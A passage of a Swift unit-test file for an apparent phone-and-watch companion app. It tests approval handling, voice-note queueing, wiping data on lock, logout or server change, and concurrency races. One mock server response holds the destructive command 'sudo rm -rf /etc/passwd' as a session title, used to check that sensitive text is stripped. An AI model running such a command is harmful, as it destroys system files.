            WatchApprovalDecisionRequest(
                approvalId: "apr-so",
                decision: .allow,
                nonce: "w-nonce-so-1",
                sentAtEpochSec: Int64(now.timeIntervalSince1970)
            ),
            now: now
        )
        XCTAssertEqual(soResp.status, .refusedSignedOut)
        XCTAssertEqual(soSummary.reachability, .unauthenticated)

        // 3. ServerId mismatch (detaching or rotated serverId) refuses without HTTP POST
        let mismatchCoord = WatchPhoneCoordinator(
            transport: noCallTransport,
            cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
            lockChecker: StaticHeadlessAppLockChecker(locked: false),
            queueStore: OfflineCaptureQueueStore(paths: paths),
            hintsStore: SharedCaptureHintsStore(paths: paths),
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(
                    profiles: [profile],
                    serverIDsByURL: [profile.urlString: "srv-DIFFERENT"]
                )
            )
        )
        _ = await mismatchCoord.trackApproval(
            WatchTrackedApproval(
                approvalId: "apr-mm",
                target: .session(sessionID: "s1", approvalID: "apr-mm", hostID: nil),
                agentKind: .coding,
                hostLabel: "homesrv",
                profileID: profile.id,
                origin: origin,
                serverID: "srv-ORIGINAL",
                createdAt: now
            ),
            profile: profile,
            now: now
        )
        let (mmResp, _) = await mismatchCoord.handleApprovalDecision(
            WatchApprovalDecisionRequest(
                approvalId: "apr-mm",
                decision: .allow,
                nonce: "w-nonce-mm-1",
                sentAtEpochSec: Int64(now.timeIntervalSince1970)
            ),
            now: now
        )
        XCTAssertEqual(mmResp.status, .error)
        XCTAssertTrue(noCallTransport.allRequests.isEmpty)

        // 4. HTTP 404 (verified server -> alreadyResolved), 409 (requiresInApp), 401 (signedOut), cross-origin redirect
        let statusSequence: [(Int?, Error?, WatchApprovalResultStatus)] = [
            (404, nil, .alreadyResolved),
            (409, nil, .refusedRequiresInApp),
            (401, nil, .refusedSignedOut),
            (nil, HeadlessClientError.crossOriginRedirectRefused, .error),
            (502, nil, .error),
        ]
        for (idx, item) in statusSequence.enumerated() {
            let status = item.0
            let thrown = item.1
            let expected = item.2
            let t = MockTransport(dataHandler: { req, _ in
                if let thrown { throw thrown }
                return (Data(), Self.makeHTTPResponse(url: req.url!, statusCode: status!))
            })
            let coord = WatchPhoneCoordinator(
                transport: t,
                cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
                lockChecker: StaticHeadlessAppLockChecker(locked: false),
                queueStore: OfflineCaptureQueueStore(paths: paths),
                hintsStore: SharedCaptureHintsStore(paths: paths),
                serverIdentityProvider: StaticWatchServerIdentityProvider(
                    snapshot: WatchServerIdentitySnapshot(
                        profiles: [profile],
                        serverIDsByURL: [profile.urlString: "srv-1"]
                    )
                )
            )
            let aprID = "apr-http-\(idx)"
            _ = await coord.trackApproval(
                WatchTrackedApproval(
                    approvalId: aprID,
                    target: .session(sessionID: "s1", approvalID: aprID, hostID: nil),
                    agentKind: .coding,
                    hostLabel: "homesrv",
                    profileID: profile.id,
                    origin: origin,
                    serverID: "srv-1",
                    createdAt: now
                ),
                profile: profile,
                now: now
            )
            let (resp, _) = await coord.handleApprovalDecision(
                WatchApprovalDecisionRequest(
                    approvalId: aprID,
                    decision: .allow,
                    nonce: "w-nonce-http-\(idx)",
                    sentAtEpochSec: Int64(now.timeIntervalSince1970)
                ),
                now: now
            )
            XCTAssertEqual(resp.status, expected, "Failed for case \(idx)")
        }
    }

    // MARK: - 6. Wrist Voice Capture -> OfflineCaptureQueueStore & App Lock Refusal

    func testVoiceCaptureEnqueuesDailyAndInboxAndRefusesWhileLockedOrSignedOut() async throws {
        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let now = Date(timeIntervalSince1970: 1_750_000_000)
        let profile = try makeProfile(name: "Home Server", url: "https://pa.example.com", kind: .standalone)

        let hintsStore = SharedCaptureHintsStore(paths: paths)
        let hints = SharedCaptureHints(
            profileID: profile.id,
            vaultsByHost: [SharedCaptureHints.defaultHostKey: [SharedVaultHint(id: "vault-main", name: "Notes")]],
            lastVaultID: "vault-main"
        )
        try hintsStore.save(hints)

        let queueStore = OfflineCaptureQueueStore(paths: paths)
        let lockChecker = MutableLockChecker(locked: false)
        let transport = MockTransport(dataHandler: { req, _ in
            (Data(), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
        })

        let coordinator = WatchPhoneCoordinator(
            transport: transport,
            cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
            lockChecker: lockChecker,
            queueStore: queueStore,
            hintsStore: hintsStore,
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(profiles: [profile])
            )
        )
        _ = await coordinator.handleAuthenticatedChanged(true, profile: profile, now: now)

        // Daily Note voice capture
        let dailyReq = WatchVoiceCaptureRequest(
            nonce: "w-voice-daily-1",
            destination: .dailyNote,
            text: "Remember to benchmark Watch sync 🚀",
            sentAtEpochSec: Int64(now.timeIntervalSince1970)
        )
        let dailyResp = await coordinator.handleVoiceCapture(dailyReq, now: now)
        XCTAssertEqual(dailyResp.status, .queued)
        XCTAssertEqual(dailyResp.destination, .dailyNote)
        XCTAssertEqual(queueStore.allItems().count, 1)
        XCTAssertEqual(queueStore.allItems().first?.destination, .dailyNote)
        XCTAssertEqual(queueStore.allItems().first?.vaultID, "vault-main")
        XCTAssertEqual(queueStore.allItems().first?.captureID, "watch-w-voice-daily-1")
        XCTAssertEqual(queueStore.allItems().first?.text, "Remember to benchmark Watch sync 🚀")

        // Duplicate nonce returns deduplicated without adding a duplicate item
        let dupResp = await coordinator.handleVoiceCapture(dailyReq, now: now.addingTimeInterval(2))
        XCTAssertEqual(dupResp.status, .deduplicated)
        XCTAssertEqual(queueStore.allItems().count, 1)

        // Inbox voice capture
        let inboxReq = WatchVoiceCaptureRequest(
            nonce: "w-voice-inbox-1",
            destination: .inboxNote,
            text: "Idea for Phase 5",
            sentAtEpochSec: Int64(now.timeIntervalSince1970)
        )
        let inboxResp = await coordinator.handleVoiceCapture(inboxReq, now: now)
        XCTAssertEqual(inboxResp.status, .queued)
        XCTAssertEqual(queueStore.allItems().count, 2)
        XCTAssertEqual(queueStore.allItems().last?.destination, .inboxNote)

        // Refuse while App Lock is locked — queue must remain untouched!
        lockChecker.setLocked(true)
        let lockedReq = WatchVoiceCaptureRequest(
            nonce: "w-voice-locked-1",
            destination: .dailyNote,
            text: "Should not be queued while locked",
            sentAtEpochSec: Int64(now.timeIntervalSince1970)
        )
        let lockedResp = await coordinator.handleVoiceCapture(lockedReq, now: now)
        XCTAssertEqual(lockedResp.status, .refusedLocked)
        XCTAssertEqual(queueStore.allItems().count, 2)
    }

    // MARK: - 7. Live Server Refresh, Wipe Paths, Defer-or-Resync & Watch State

    func testRefreshFromServerHubAndWipePathsAndDeferOrResync() async throws {
        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let now = Date(timeIntervalSince1970: 1_750_000_000)
        let hubProfile = try makeProfile(name: "Family Hub", url: "https://hub.example.com", kind: .hub)
        let secondProfile = try makeProfile(name: "Work Box", url: "https://work.example.com", kind: .standalone)

        let hubSummaryJSON = """
        {
          "totals": {
            "needYou": 2,
            "running": 3,
            "unread": 1,
            "idle": 0,
            "queued": 0,
            "byKind": {
              "coding": { "needYou": 1, "running": 2, "unread": 0, "idle": 0 },
              "pocket": { "needYou": 1, "running": 1, "unread": 1 }
            }
          },
          "hosts": [
            {
              "hostId": "h-alpha",
              "label": "Alpha Box",
              "online": true,
              "platform": "linux",
              "status": "ok",
              "fetchedAt": 1750000000000,
              "summary": {
                "needYou": 2,
                "running": 3,
                "unread": 1,
                "idle": 0,
                "queued": 0,
                "byKind": {
                  "coding": { "needYou": 1, "running": 2, "unread": 0, "idle": 0 },
                  "pocket": { "needYou": 1, "running": 1, "unread": 1 }
                },
                "computedAt": 1750000000000
              }
            }
          ],
          "computedAt": 1750000000000
        }
        """

        // Server responses include sensitive titles/commands to verify they are discarded.
        let sessionsJSON = """
        {
          "sessions": [
            {
              "id": "sess-alpha-1",
              "title": "SECRET sudo rm -rf /etc/passwd",
              "pendingApprovalsCount": 1,
              "pendingApprovalId": "apr-hub-code-1"
            }
          ]
        }
        """
        let chatsJSON = """
        {
          "chats": [
            {
              "id": "chat-alpha-1",
              "title": "Private Financial Plan",
              "awaitingApproval": true,
              "pendingApprovalId": "apr-hub-pocket-1"
            }
          ]
        }
        """

        let transport = MockTransport(dataHandler: { req, _ in
            switch req.url?.path {
            case "/api/hub/agents/summary":
                return (Data(hubSummaryJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            case "/h/h-alpha/api/sessions":
                return (Data(sessionsJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            case "/h/h-alpha/api/planner/chats":
                return (Data(chatsJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            default:
                XCTFail("Unexpected path \(req.url?.path ?? "nil")")
                return (Data(), Self.makeHTTPResponse(url: req.url!, statusCode: 404))
            }
        })

        let lockChecker = MutableLockChecker(locked: false)
        let coordinator = WatchPhoneCoordinator(
            transport: transport,
            cookieProvider: StaticCookieProvider(cookie: "pocketagent_hub_sid=valid"),
            lockChecker: lockChecker,
            queueStore: OfflineCaptureQueueStore(paths: paths),
            hintsStore: SharedCaptureHintsStore(paths: paths),
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(
                    profiles: [hubProfile, secondProfile],
                    serverIDsByURL: [hubProfile.urlString: "hub-srv-1"]
                )
            )
        )

        let synced = await coordinator.refreshFromServer(profile: hubProfile, now: now)
        XCTAssertEqual(synced.reachability, .online)
        XCTAssertEqual(synced.pendingApprovalsCount, 2)
        XCTAssertEqual(synced.runningAgentsCount, 3)
        XCTAssertEqual(synced.pendingApprovals.count, 2)
        // Verify zero sensitive titles/commands made it into wire JSON
        let wireData = try WatchMessageCodec.encodeToData(.summarySync(synced))
        let wireString = try XCTUnwrap(String(data: wireData, encoding: .utf8))
        XCTAssertFalse(wireString.contains("SECRET"))
        XCTAssertFalse(wireString.contains("rm -rf"))
        XCTAssertFalse(wireString.contains("Financial"))
        XCTAssertFalse(wireString.contains("sess-alpha-1"))
        XCTAssertFalse(wireString.contains("chat-alpha-1"))

        // Defer-or-resync: stays pending until markSummaryPushed, and re-checks lock before resync!
        let needsPushBefore = await coordinator.needsSummaryPush()
        XCTAssertTrue(needsPushBefore)
        lockChecker.setLocked(true)
        let resyncWhileLocked = await coordinator.summaryForResync(now: now)
        XCTAssertEqual(resyncWhileLocked.reachability, .locked)
        XCTAssertTrue(resyncWhileLocked.pendingApprovals.isEmpty)
        lockChecker.setLocked(false)

        // Re-populate and verify wipe on logout
        _ = await coordinator.refreshFromServer(profile: hubProfile, now: now)
        await coordinator.markSummaryPushed()
        let needsPushAfterMark = await coordinator.needsSummaryPush()
        XCTAssertFalse(needsPushAfterMark)

        let afterLogout = await coordinator.handleAuthenticatedChanged(false, profile: hubProfile, now: now)
        XCTAssertEqual(afterLogout.reachability, .unauthenticated)
        XCTAssertTrue(afterLogout.pendingApprovals.isEmpty)
        XCTAssertEqual(afterLogout.pendingApprovalsCount, 0)
        let idsAfterLogout = await coordinator.currentTrackedApprovalIDs()
        XCTAssertTrue(idsAfterLogout.isEmpty)

        // Wipe on server switch
        _ = await coordinator.refreshFromServer(profile: hubProfile, now: now)
        let afterSwitch = await coordinator.handleServerSwitched(to: secondProfile, now: now)
        XCTAssertEqual(afterSwitch.serverLabel, "Work Box")
        XCTAssertTrue(afterSwitch.pendingApprovals.isEmpty)
        let idsAfterSwitch = await coordinator.currentTrackedApprovalIDs()
        XCTAssertTrue(idsAfterSwitch.isEmpty)

        // Wipe on server deletion (last server removed -> unconfigured)
        _ = await coordinator.refreshFromServer(profile: hubProfile, now: now)
        let afterDelete = await coordinator.handleServerDeleted(
            hubProfile,
            remainingActiveProfile: nil,
            now: now
        )
        XCTAssertEqual(afterDelete.reachability, .unconfigured)
        XCTAssertEqual(afterDelete.serverLabel, "PocketAgent")
        XCTAssertTrue(afterDelete.pendingApprovals.isEmpty)
    }

    func testWatchCompanionStateClearsCardsOnLockSignOutAndResolution() {
        let card = WatchPendingApprovalCard(
            approvalId: "apr-1",
            agentKind: .coding,
            hostLabel: "homesrv",
            createdAtEpochSec: 1_750_000_000
        )
        var state = WatchCompanionState()
        state.applySummary(
            WatchSummaryPayload(
                reachability: .online,
                serverLabel: "Home",
                pendingApprovalsCount: 1,
                runningAgentsCount: 2,
                pendingApprovals: [card],
                updatedAtEpochSec: 1_750_000_000
            )
        )
        XCTAssertEqual(state.summary.pendingApprovals.count, 1)

        state.markApprovalInFlight("apr-1")
        XCTAssertTrue(state.inFlightApprovalIDs.contains("apr-1"))

        state.applyApprovalResponse(
            WatchApprovalDecisionResponse(
                approvalId: "apr-1",
                nonce: "w-nonce-1",
                status: .resolved,
                message: "Allowed."
            )
        )
        XCTAssertFalse(state.inFlightApprovalIDs.contains("apr-1"))
        XCTAssertTrue(state.summary.pendingApprovals.isEmpty)
        XCTAssertEqual(state.summary.pendingApprovalsCount, 0)

        // Refused locked clears everything to locked neutral state
        state.applySummary(
            WatchSummaryPayload(
                reachability: .online,
                serverLabel: "Home",
                pendingApprovalsCount: 1,
                runningAgentsCount: 1,
                pendingApprovals: [card],
                updatedAtEpochSec: 1_750_000_000
            )
        )
        state.applyApprovalResponse(
            WatchApprovalDecisionResponse(
                approvalId: "apr-1",
                nonce: "w-nonce-2",
                status: .refusedLocked,
                message: "Unlock PocketAgent on iPhone."
            )
        )
        XCTAssertEqual(state.summary.reachability, .locked)
        XCTAssertTrue(state.summary.pendingApprovals.isEmpty)
        XCTAssertTrue(state.inFlightApprovalIDs.isEmpty)
    }

    // MARK: - 8. Concurrency / Actor Reentrancy Tests (Round 1 Fixes)

    /// Deterministic two-way synchronization gate (zero sleeps) for suspending
    /// async mocks mid-flight while a lock/logout/switch wipe runs on the actor.
    private final class AsyncBarrierGate: @unchecked Sendable {
        private let lock = NSLock()
        private var entered = false
        private var released = false
        private var enterWaiter: CheckedContinuation<Void, Never>?
        private var releaseWaiter: CheckedContinuation<Void, Never>?

        private func registerArrival(_ cont: CheckedContinuation<Void, Never>) -> (CheckedContinuation<Void, Never>?, Bool) {
            lock.lock()
            defer { lock.unlock() }
            entered = true
            let waiter = enterWaiter
            enterWaiter = nil
            let shouldResumeNow = released
            if !shouldResumeNow {
                releaseWaiter = cont
            }
            return (waiter, shouldResumeNow)
        }

        private func registerEnterWaiter(_ cont: CheckedContinuation<Void, Never>) -> Bool {
            lock.lock()
            defer { lock.unlock() }
            if entered { return true }
            enterWaiter = cont
            return false
        }

        func arriveAndWaitForRelease() async {
            await withCheckedContinuation { (cont: CheckedContinuation<Void, Never>) in
                let (waiter, shouldResumeNow) = registerArrival(cont)
                waiter?.resume()
                if shouldResumeNow {
                    cont.resume()
                }
            }
        }

        func waitUntilArrived() async {
            await withCheckedContinuation { (cont: CheckedContinuation<Void, Never>) in
                if registerEnterWaiter(cont) {
                    cont.resume()
                }
            }
        }

        func release() {
            lock.lock()
            released = true
            let waiter = releaseWaiter
            releaseWaiter = nil
            lock.unlock()
            waiter?.resume()
        }
    }

    private final class SuspendableTransport: HeadlessHTTPTransport, @unchecked Sendable {
        private let lock = NSLock()
        private var recorded: [URLRequest] = []
        private let suspendPath: String?
        private let gate: AsyncBarrierGate?
        private let handler: @Sendable (URLRequest, OriginGuard) throws -> (Data, HTTPURLResponse)

        init(
            suspendPath: String?,
            gate: AsyncBarrierGate?,
            handler: @escaping @Sendable (URLRequest, OriginGuard) throws -> (Data, HTTPURLResponse)
        ) {
            self.suspendPath = suspendPath
            self.gate = gate
            self.handler = handler
        }

        var allRequests: [URLRequest] {
            lock.lock()
            defer { lock.unlock() }
            return recorded
        }

        private func record(_ request: URLRequest) {
            lock.lock()
            recorded.append(request)
            lock.unlock()
        }

        func data(for request: URLRequest, originGuard: OriginGuard) async throws -> (Data, HTTPURLResponse) {
            record(request)
            if let suspendPath, let gate, request.url?.path == suspendPath {
                await gate.arriveAndWaitForRelease()
            }
            return try handler(request, originGuard)
        }

        func streamSSE(
            for request: URLRequest,
            originGuard: OriginGuard,
            maxBytes: Int,
            onLine: @Sendable (String) -> Bool
        ) async throws -> HTTPURLResponse {
            record(request)
            if let suspendPath, let gate, request.url?.path == suspendPath {
                await gate.arriveAndWaitForRelease()
            }
            return try handler(request, originGuard).1
        }
    }

    private struct SuspendableCookieProvider: SessionCookieProvider, Sendable {
        let cookie: String?
        let gate: AsyncBarrierGate

        func cookieHeader(for url: URL) async -> String? {
            await gate.arriveAndWaitForRelease()
            return cookie
        }
    }

    private struct SuspendableIdentityProvider: WatchServerIdentityProvider, Sendable {
        let snapshot: WatchServerIdentitySnapshot
        let gate: AsyncBarrierGate

        func currentServerIdentity() async -> WatchServerIdentitySnapshot {
            await gate.arriveAndWaitForRelease()
            return snapshot
        }
    }

    func testRefreshAbandonedWhenLockedDuringSuspendedTransportAndRecoversOnUnlock() async throws {
        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let now = Date(timeIntervalSince1970: 1_750_000_000)
        let profile = try makeProfile(name: "Secret Server", url: "https://pa.example.com", kind: .standalone)

        let summaryJSON = """
        {
          "needYou": 2,
          "running": 3,
          "unread": 0,
          "idle": 0,
          "queued": 0,
          "byKind": {
            "coding": { "needYou": 1, "running": 2, "unread": 0, "idle": 0 },
            "pocket": { "needYou": 1, "running": 1, "unread": 0 }
          },
          "computedAt": 1750000000000
        }
        """
        let sessionsJSON = """
        {
          "sessions": [
            { "id": "sess-1", "pendingApprovalsCount": 1, "pendingApprovalId": "apr-stale-1" }
          ]
        }
        """
        let chatsJSON = """
        {
          "chats": [
            { "id": "chat-1", "awaitingApproval": true, "pendingApprovalId": "apr-stale-2" }
          ]
        }
        """

        let sessionsGate = AsyncBarrierGate()
        let transport = SuspendableTransport(
            suspendPath: "/api/sessions",
            gate: sessionsGate
        ) { req, _ in
            switch req.url?.path {
            case "/api/agents/summary":
                return (Data(summaryJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            case "/api/sessions":
                return (Data(sessionsJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            case "/api/planner/chats":
                return (Data(chatsJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            default:
                return (Data(), Self.makeHTTPResponse(url: req.url!, statusCode: 404))
            }
        }

        let lockChecker = MutableLockChecker(locked: false)
        let coordinator = WatchPhoneCoordinator(
            transport: transport,
            cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
            lockChecker: lockChecker,
            queueStore: OfflineCaptureQueueStore(paths: paths),
            hintsStore: SharedCaptureHintsStore(paths: paths),
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(
                    profiles: [profile],
                    serverIDsByURL: [profile.urlString: "srv-1"]
                )
            )
        )

        // Start refresh; it will receive 200 on /api/agents/summary and suspend on /api/sessions.
        let refreshTask = Task {
            await coordinator.refreshFromServerOutcome(profile: profile, now: now)
        }
        await sessionsGate.waitUntilArrived()

        // Engage App Lock mid-flight while /api/sessions is suspended!
        lockChecker.setLocked(true)
        let lockedSummary = await coordinator.handleAppLockChanged(
            isLocked: true,
            activeProfile: profile,
            now: now.addingTimeInterval(1)
        )
        XCTAssertEqual(lockedSummary.reachability, .locked)
        XCTAssertEqual(lockedSummary.serverLabel, "PocketAgent")
        XCTAssertTrue(lockedSummary.pendingApprovals.isEmpty)
        let needsPushAfterLock = await coordinator.needsSummaryPush()
        XCTAssertTrue(needsPushAfterLock)

        // Release the suspended /api/sessions response carrying stale approvals.
        sessionsGate.release()
        let outcome = await refreshTask.value

        // Abandoned: must NOT write stale approvals, must NOT publish online summary,
        // and must NOT continue to /api/planner/chats.
        XCTAssertTrue(outcome.wasAbandoned)
        XCTAssertEqual(outcome.summary.reachability, .locked)
        let latestAfterAbandon = await coordinator.currentLatestSummary()
        XCTAssertEqual(latestAfterAbandon.reachability, .locked)
        XCTAssertEqual(latestAfterAbandon.serverLabel, "PocketAgent")
        XCTAssertEqual(latestAfterAbandon.pendingApprovalsCount, 0)
        XCTAssertTrue(latestAfterAbandon.pendingApprovals.isEmpty)
        let trackedAfterAbandon = await coordinator.currentTrackedApprovalIDs()
        XCTAssertTrue(trackedAfterAbandon.isEmpty)
        XCTAssertFalse(transport.allRequests.contains { $0.url?.path == "/api/planner/chats" })

        // Unlocking later allows a fresh refresh to succeed cleanly (defer-or-resync).
        lockChecker.setLocked(false)
        _ = await coordinator.handleAppLockChanged(isLocked: false, activeProfile: profile, now: now.addingTimeInterval(5))
        let freshOutcome = await coordinator.refreshFromServerOutcome(profile: profile, now: now.addingTimeInterval(6))
        XCTAssertFalse(freshOutcome.wasAbandoned)
        XCTAssertEqual(freshOutcome.summary.reachability, .online)
        XCTAssertEqual(freshOutcome.summary.pendingApprovalsCount, 2)
        XCTAssertEqual(freshOutcome.summary.pendingApprovals.count, 2)
        let trackedAfterUnlock = await coordinator.currentTrackedApprovalIDs()
        XCTAssertEqual(trackedAfterUnlock, Set(["apr-stale-1", "apr-stale-2"]))
    }

    func testRefreshAbandonedOnLogoutServerSwitchAndServerDeleteDuringSuspendedTransport() async throws {
        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let now = Date(timeIntervalSince1970: 1_750_000_000)
        let profileA = try makeProfile(name: "Server A", url: "https://a.example.com", kind: .standalone)
        let profileB = try makeProfile(name: "Server B", url: "https://b.example.com", kind: .standalone)

        let summaryJSON = """
        {
          "needYou": 1,
          "running": 2,
          "unread": 0,
          "idle": 0,
          "queued": 0,
          "byKind": {
            "coding": { "needYou": 1, "running": 2, "unread": 0, "idle": 0 },
            "pocket": { "needYou": 0, "running": 0, "unread": 0 }
          },
          "computedAt": 1750000000000
        }
        """
        let sessionsJSON = """
        {
          "sessions": [
            { "id": "sess-a", "pendingApprovalsCount": 1, "pendingApprovalId": "apr-a-1" }
          ]
        }
        """

        // 1. Logout during suspended /api/agents/summary
        do {
            let gate = AsyncBarrierGate()
            let transport = SuspendableTransport(suspendPath: "/api/agents/summary", gate: gate) { req, _ in
                if req.url?.path == "/api/agents/summary" {
                    return (Data(summaryJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
                }
                return (Data(sessionsJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            }
            let coord = WatchPhoneCoordinator(
                transport: transport,
                cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
                lockChecker: StaticHeadlessAppLockChecker(locked: false),
                queueStore: OfflineCaptureQueueStore(paths: paths),
                hintsStore: SharedCaptureHintsStore(paths: paths),
                serverIdentityProvider: StaticWatchServerIdentityProvider(
                    snapshot: WatchServerIdentitySnapshot(profiles: [profileA, profileB])
                )
            )
            let task = Task { await coord.refreshFromServerOutcome(profile: profileA, now: now) }
            await gate.waitUntilArrived()
            _ = await coord.handleAuthenticatedChanged(false, profile: profileA, now: now)
            gate.release()
            let outcome = await task.value

            XCTAssertTrue(outcome.wasAbandoned)
            let latest = await coord.currentLatestSummary()
            XCTAssertEqual(latest.reachability, .unauthenticated)
            XCTAssertEqual(latest.pendingApprovalsCount, 0)
            XCTAssertTrue(latest.pendingApprovals.isEmpty)
            let tracked = await coord.currentTrackedApprovalIDs()
            XCTAssertTrue(tracked.isEmpty)
            XCTAssertFalse(transport.allRequests.contains { $0.url?.path == "/api/sessions" })
        }

        // 2. Server switch (A -> B) during suspended /api/agents/summary
        do {
            let gate = AsyncBarrierGate()
            let transport = SuspendableTransport(suspendPath: "/api/agents/summary", gate: gate) { req, _ in
                if req.url?.path == "/api/agents/summary" {
                    return (Data(summaryJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
                }
                return (Data(sessionsJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            }
            let coord = WatchPhoneCoordinator(
                transport: transport,
                cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
                lockChecker: StaticHeadlessAppLockChecker(locked: false),
                queueStore: OfflineCaptureQueueStore(paths: paths),
                hintsStore: SharedCaptureHintsStore(paths: paths),
                serverIdentityProvider: StaticWatchServerIdentityProvider(
                    snapshot: WatchServerIdentitySnapshot(profiles: [profileA, profileB])
                )
            )
            let task = Task { await coord.refreshFromServerOutcome(profile: profileA, now: now) }
            await gate.waitUntilArrived()
            _ = await coord.handleServerSwitched(to: profileB, now: now)
            gate.release()
            let outcome = await task.value

            XCTAssertTrue(outcome.wasAbandoned)
            let latest = await coord.currentLatestSummary()
            XCTAssertEqual(latest.serverLabel, "Server B")
            XCTAssertEqual(latest.reachability, .offline)
            XCTAssertTrue(latest.pendingApprovals.isEmpty)
            let tracked = await coord.currentTrackedApprovalIDs()
            XCTAssertTrue(tracked.isEmpty)
        }

        // 3. Server deletion during suspended /api/agents/summary
        do {
            let gate = AsyncBarrierGate()
            let transport = SuspendableTransport(suspendPath: "/api/agents/summary", gate: gate) { req, _ in
                if req.url?.path == "/api/agents/summary" {
                    return (Data(summaryJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
                }
                return (Data(sessionsJSON.utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            }
            let coord = WatchPhoneCoordinator(
                transport: transport,
                cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
                lockChecker: StaticHeadlessAppLockChecker(locked: false),
                queueStore: OfflineCaptureQueueStore(paths: paths),
                hintsStore: SharedCaptureHintsStore(paths: paths),
                serverIdentityProvider: StaticWatchServerIdentityProvider(
                    snapshot: WatchServerIdentitySnapshot(profiles: [profileA])
                )
            )
            let task = Task { await coord.refreshFromServerOutcome(profile: profileA, now: now) }
            await gate.waitUntilArrived()
            _ = await coord.handleServerDeleted(profileA, remainingActiveProfile: nil, now: now)
            gate.release()
            let outcome = await task.value

            XCTAssertTrue(outcome.wasAbandoned)
            let latest = await coord.currentLatestSummary()
            XCTAssertEqual(latest.reachability, .unconfigured)
            XCTAssertEqual(latest.serverLabel, "PocketAgent")
            XCTAssertTrue(latest.pendingApprovals.isEmpty)
            let tracked = await coord.currentTrackedApprovalIDs()
            XCTAssertTrue(tracked.isEmpty)
        }
    }

    func testApprovalDecisionBlocksPOSTAndPreservesNonceWhenLockedDuringCookieOrIdentityAwaits() async throws {
        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let now = Date(timeIntervalSince1970: 1_750_000_000)
        let profile = try makeProfile(name: "Home Server", url: "https://pa.example.com", kind: .standalone)
        let origin = try XCTUnwrap(profile.origin)

        let tracked = WatchTrackedApproval(
            approvalId: "apr-race-1",
            target: .session(sessionID: "sess-1", approvalID: "apr-race-1", hostID: nil),
            agentKind: .coding,
            hostLabel: "Home Server",
            profileID: profile.id,
            origin: origin,
            serverID: "srv-1",
            createdAt: now
        )

        // Subcase A: Lock engages during `await cookieProvider.cookieHeader(for:)`
        do {
            let cookieGate = AsyncBarrierGate()
            let lockChecker = MutableLockChecker(locked: false)
            let transport = MockTransport(dataHandler: { req, _ in
                XCTFail("POST must NOT be sent when lock engaged during cookie await")
                return (Data(), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            })
            let coord = WatchPhoneCoordinator(
                transport: transport,
                cookieProvider: SuspendableCookieProvider(cookie: "pocketagent_sid=valid", gate: cookieGate),
                lockChecker: lockChecker,
                queueStore: OfflineCaptureQueueStore(paths: paths),
                hintsStore: SharedCaptureHintsStore(paths: paths),
                serverIdentityProvider: StaticWatchServerIdentityProvider(
                    snapshot: WatchServerIdentitySnapshot(
                        profiles: [profile],
                        serverIDsByURL: [profile.urlString: "srv-1"]
                    )
                )
            )
            _ = await coord.trackApproval(tracked, profile: profile, now: now)

            let req = WatchApprovalDecisionRequest(
                approvalId: "apr-race-1",
                decision: .allow,
                nonce: "w-nonce-cookie-race",
                sentAtEpochSec: Int64(now.timeIntervalSince1970)
            )
            let task = Task { await coord.handleApprovalDecision(req, now: now) }
            await cookieGate.waitUntilArrived()

            // Lock engages while cookie lookup is suspended.
            lockChecker.setLocked(true)
            _ = await coord.handleAppLockChanged(isLocked: true, activeProfile: profile, now: now)
            cookieGate.release()

            let (resp, summary) = await task.value
            XCTAssertEqual(resp.status, .refusedLocked)
            XCTAssertEqual(summary.reachability, .locked)
            XCTAssertTrue(transport.allRequests.isEmpty)
            let nonceBurned = await coord.isNonceRecorded("w-nonce-cookie-race", now: now)
            XCTAssertFalse(nonceBurned, "Nonce must not be consumed when aborted before POST")
        }

        // Subcase B: Lock engages during `await serverIdentityProvider.currentServerIdentity()` (final await before POST)
        // Also verifies that after unlocking and re-tracking, normal flow with the same nonce succeeds!
        do {
            let identityGate = AsyncBarrierGate()
            let lockChecker = MutableLockChecker(locked: false)
            let transport = MockTransport(dataHandler: { req, _ in
                XCTAssertEqual(req.httpMethod, "POST")
                XCTAssertEqual(req.url?.path, "/api/sessions/sess-1/permissions/apr-race-1")
                return (Data("{\"ok\":true}".utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            })
            let coord = WatchPhoneCoordinator(
                transport: transport,
                cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
                lockChecker: lockChecker,
                queueStore: OfflineCaptureQueueStore(paths: paths),
                hintsStore: SharedCaptureHintsStore(paths: paths),
                serverIdentityProvider: SuspendableIdentityProvider(
                    snapshot: WatchServerIdentitySnapshot(
                        profiles: [profile],
                        serverIDsByURL: [profile.urlString: "srv-1"]
                    ),
                    gate: identityGate
                )
            )
            _ = await coord.trackApproval(tracked, profile: profile, now: now)

            let req = WatchApprovalDecisionRequest(
